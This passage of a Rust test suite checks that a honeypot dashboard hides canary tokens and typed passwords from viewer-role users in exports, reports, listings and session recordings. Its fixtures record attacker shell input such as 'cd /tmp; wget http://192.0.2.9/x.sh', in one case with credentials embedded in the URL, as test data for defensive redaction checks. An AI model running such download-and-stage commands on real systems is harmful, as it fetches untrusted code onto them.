        assert_eq!((status, serde_json::from_str::<Value>(&answer).unwrap()["query"].as_str()), (StatusCode::OK, Some(text)), "{answer}");
    }

    let (status, answer) = walk.get("viewer", "/api/v1/export/history.json").await;
    assert_eq!(status, StatusCode::OK, "{answer}");
    // Few letters in common can be chance, or a guess: they stay. More of
    // them take the whole run with them, and the coded texts too.
    for guess in &guesses {
        assert!(answer.contains(guess.as_str()), "{guess} in {answer}");
    }
    assert!(answer.contains(&format!("{}[[redacted]]", guesses.last().unwrap())), "{answer}");
    for lead in ["", "a", "ab"] {
        assert!(!answer.contains(&in_base64(lead)[..40]), "{lead:?}: {answer}");
    }
    // Neither the time a search took nor a changing order is part of it.
    let answer: Value = serde_json::from_str(&answer).unwrap();
    assert_eq!(answer.as_object().unwrap().keys().collect::<Vec<_>>(), ["hits"]);
    let sort = searches.lock().unwrap().iter().filter_map(|(_, sent)| serde_json::from_str::<Value>(sent).ok()).find(|sent| sent["sort"].as_array().is_some_and(|sort| sort.len() > 1));
    assert!(sort.is_some(), "events of the same time have an order");
}

/// A list of tokens that does not answer holds nobody up for longer than the
/// one limit, whoever they waited behind.
#[tokio::test]
async fn a_token_list_that_hangs_holds_a_viewer_up_once() {
    let hanging = Router::new().fallback(std::future::pending::<StatusCode>);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let url = format!("http://{}", listener.local_addr().expect("address"));
    tokio::spawn(async move { axum::serve(listener, hanging).await.ok() });
    let walk = Walk::over(url, Asked::default());
    for known in [false, true] {
        if known {
            crate::canary_values::seed(&walk.state.es);
        }
        let waits = (0..4u64).map(|turn| {
            let state = walk.state.clone();
            async move {
                tokio::time::sleep(std::time::Duration::from_millis(turn * 900)).await;
                let began = std::time::Instant::now();
                (crate::canary_values::current(&state).await.is_ok(), began.elapsed())
            }
        });
        for (answered, waited) in futures::future::join_all(waits).await {
            assert_eq!(answered, known);
            assert!(waited < std::time::Duration::from_millis(3500), "waited {waited:?}");
        }
    }
}

/// Without the token records nothing can be left out, so a viewer is not
/// answered; an administrator's read does not depend on them.
#[tokio::test]
async fn a_viewer_is_not_answered_while_the_token_records_are_unread() {
    let walk = Walk::over("http://127.0.0.1:9/no-token-records".to_string(), Asked::default());
    let (status, text) = walk.get("viewer", "/api/v1/canarytokens/types").await;
    assert_eq!(status, StatusCode::BAD_GATEWAY, "{text}");
    let (status, text) = walk.get("admin", "/api/v1/canarytokens/types").await;
    assert_eq!(status, StatusCode::OK, "{text}");
}

/// A generated report says at its making whether it names a token: its file
/// cannot be redacted afterwards.
#[tokio::test]
async fn a_report_is_marked_by_what_it_is_drawn_from() {
    let definition = |title: &str| {
        serde_json::from_value::<crate::reports_store::ReportDefinition>(json!({"id": "d", "name": "weekly", "template": "executive", "theme": "dark",
            "branding": {"title": title}}))
        .unwrap()
    };
    let empty = Router::new().fallback(|| async {
        axum::Json(json!({"timed_out": false, "_shards": {"total": 1, "successful": 1, "failed": 0}, "hits": {"total": {"value": 0, "relation": "eq"}, "hits": []}, "aggregations": {"tokens": {"buckets": []}}, "found": false, "result": "created"}))
    });
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind stub");
    let url = format!("http://{}", listener.local_addr().expect("stub addr"));
    tokio::spawn(async move { axum::serve(listener, empty).await.ok() });
    let quiet = Walk::over(url, Asked::default());
    let plain = crate::reports_api::render_definition_to_stored(&quiet.state, &definition("Weekly"), "manual", None).await.expect("renders");
    assert!(plain.viewer_readable);

    let walk = Walk::new().await;
    let naming = crate::reports_api::render_definition_to_stored(&walk.state, &definition("Weekly"), "manual", None).await.expect("renders");
    assert!(!naming.viewer_readable);
}

/// The lists name a viewer only the reports the viewer can open.
#[tokio::test]
async fn a_viewer_s_report_lists_hold_only_what_the_viewer_can_open() {
    let walk = Walk::new().await;
    for uri in ["/api/v1/store/generated-reports", "/api/v1/store/generated-reports?paging=cursor&q=weekly", "/api/v1/reports/history", "/api/v1/reports/page"] {
        for (role, asked_for) in [("viewer", true), ("admin", false)] {
            walk.asked.lock().unwrap().clear();
            let (status, text) = walk.get(role, uri).await;
            assert_eq!(status, StatusCode::OK, "{uri} {role}: {text}");
            let asked = walk.asked.lock().unwrap();
            let searches: Vec<Value> = asked.iter().filter(|(path, _)| path.starts_with("/dashboard-generated-reports-v1/_search") || path.starts_with("/_search"))
                .map(|(_, body)| serde_json::from_str(body).unwrap()).collect();
            assert!(!searches.is_empty(), "{uri} {role}: {asked:?}");
            for search in searches {
                let query = search["query"].to_string();
                assert_eq!(query.contains(r#"{"term":{"viewer_readable":true}}"#), asked_for, "{uri} {role}: {query}");
            }
        }
    }
}

/// The same for a password somebody typed, where the report prints it.
#[test]
fn a_report_that_prints_a_typed_password_is_for_administrators() {
    // The router's set-up and the rendering need more stack than a test thread has in a debug build.
    let run = || tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap().block_on(report_for_administrators());
    std::thread::Builder::new().stack_size(16 << 20).spawn(run).unwrap().join().unwrap();
}

async fn report_for_administrators() {
    async fn made(command: &str, elements: &[&str]) -> bool {
        let record = json!({"_id": "e1", "_index": "i", "_source": {"@timestamp": "2026-12-01T00:00:00Z", "event": {"sensor": "cowrie"}, "source": {"ip": "192.0.2.1"},
            "honeypot": {"canonical_command": command, "event": "cowrie.command.input"}}});
        let answer = json!({"timed_out": false, "_shards": {"total": 1, "successful": 1, "failed": 0}, "hits": {"total": {"value": 1, "relation": "eq"}, "hits": [record]}, "aggregations": {"tokens": {"buckets": []}}, "found": false, "result": "created"});
        let store = Router::new().fallback(move || {
            let answer = answer.clone();
            async move { axum::Json(answer) }
        });
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind stub");
        let url = format!("http://{}", listener.local_addr().expect("stub addr"));
        tokio::spawn(async move { axum::serve(listener, store).await.ok() });
        let walk = Walk::over(url, Asked::default());
        let definition = serde_json::from_value(json!({"id": "d", "name": "weekly", "template": "security", "theme": "dark", "elements": elements})).unwrap();
        crate::reports_api::render_definition_to_stored(&walk.state, &definition, "manual", None).await.expect("renders").viewer_readable
    }
    let rows = [crate::report_pdf::ELEMENT_COVER, crate::report_pdf::ELEMENT_EVENT_APPENDIX];
    assert!(made("cd /tmp; wget http://192.0.2.9/x.sh", &rows).await);
    assert!(!made("cd /tmp; wget http://u1:P7x9Kq@h1.example/x.sh", &rows).await);
    assert!(made("cd /tmp; wget http://u1:P7x9Kq@h1.example/x.sh", &rows[..1]).await, "no row is printed");
}

/// Every form a recording is handed out in, the frames read one after another.
#[tokio::test]
async fn a_viewer_s_recording_names_no_token() {
    let walk = Walk::new().await;
    let read = |role: &'static str, tail: &'static str| {
        let walk = &walk;
        async move {
            let address = format!("/api/v1/recordings/{}{tail}", "a".repeat(64));
            let (status, text) = walk.get(role, &address).await;
            assert_eq!(status, StatusCode::OK, "{role} {address}: {text}");
            text
        }
    };
    let frames = |cast: &str| cast.lines().skip(1).map(|line| serde_json::from_str::<Value>(line).unwrap()[2].as_str().unwrap().to_string()).collect::<String>();
    for role in ["viewer", "admin"] {
        let replay: Value = serde_json::from_str(&read(role, "").await).unwrap();
        let ttylog = base64::Engine::decode(&base64::engine::general_purpose::STANDARD, replay["ttylog_base64"].as_str().unwrap()).unwrap();
        let shown = [frames(&read(role, "/cast").await), played(read(role, "/raw").await.as_bytes()), replay["transcript"].as_str().unwrap().to_string(), played(&ttylog)];
        for text in shown {
            assert_eq!(text.matches(VEILED).count(), if role == "admin" { 2 } else { 0 }, "{role}: {text}");
            assert!(text.contains("wget https://canary.test/x/"), "{role}: {text}");
        }
    }
}

/// The token records as a test hands them out: the ids minted, and whether a
/// shard of their index failed.
type Records = Arc<std::sync::Mutex<(Vec<&'static str>, u64)>>;

async fn records_stub(records: Records) -> String {
    let app = Router::new().fallback(move |uri: axum::http::Uri| {
        let records = records.clone();
        async move {
            let (ids, failed) = records.lock().unwrap().clone();
            let minted = uri.path().starts_with("/dashboard-canarytokens-v1/");
            let documents: Vec<Value> = if minted {
                ids.iter().map(|id| json!({"_id": id, "_source": {"id": id}, "sort": [1]})).collect()
            } else {
                let path = ["hush", "veiledtoken0123456789abcd", "newtoken9876543210gfedcba"].map(|id| format!("/x/{id}")).join(" ");
                vec![json!({"_id": "p", "_index": "traefik-v1-r", "sort": [1], "_source": {"@timestamp": "2026-12-01T10:00:00.000Z", "event": {"sensor": "traefik"}, "source": {"ip": "192.0.2.7"}, "url": {"path": path}}})]
            };
            let failed = if minted { failed } else { 0 };
            axum::Json(json!({"timed_out": false, "_shards": {"total": 2, "successful": 2 - failed, "failed": failed},
                "hits": {"total": {"value": documents.len(), "relation": "eq"}, "hits": documents}, "aggregations": {"tokens": {"buckets": []}}}))
        }
    });
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind stub");
    let url = format!("http://{}", listener.local_addr().expect("stub addr"));
    tokio::spawn(async move { axum::serve(listener, app).await.ok() });
    url
}

/// A read of the records that is not whole is no read: it neither answers a
/// first viewer nor takes away what is known. A token made since is hidden
/// from the next request.
#[tokio::test]
async fn the_token_records_are_read_whole_and_for_every_request() {
    let records = Records::new(std::sync::Mutex::new((vec![VEILED], 1)));
    let walk = Walk::over(records_stub(records.clone()).await, Asked::default());
    let (status, text) = walk.get("viewer", "/api/v1/events").await;
    assert_eq!(status, StatusCode::BAD_GATEWAY, "a first read with a failed shard: {text}");

    records.lock().unwrap().1 = 0;
    let (status, text) = walk.get("viewer", "/api/v1/events").await;
    assert_eq!(status, StatusCode::OK, "{text}");
    assert!(!text.contains(VEILED) && text.contains("newtoken"), "{text}");

    *records.lock().unwrap() = (Vec::new(), 1);
    let (status, text) = walk.get("viewer", "/api/v1/events").await;
    assert_eq!(status, StatusCode::OK, "a later read that fails keeps the known ids: {text}");
    assert!(!text.contains(VEILED), "{text}");

    *records.lock().unwrap() = (vec!["newtoken9876543210gfedcba"], 0);
    let (status, text) = walk.get("viewer", "/api/v1/events").await;
    assert_eq!(status, StatusCode::OK, "{text}");
    assert!(!text.contains("newtoken") && !text.contains(VEILED), "the new one is hidden at once, the gone one still: {text}");
}
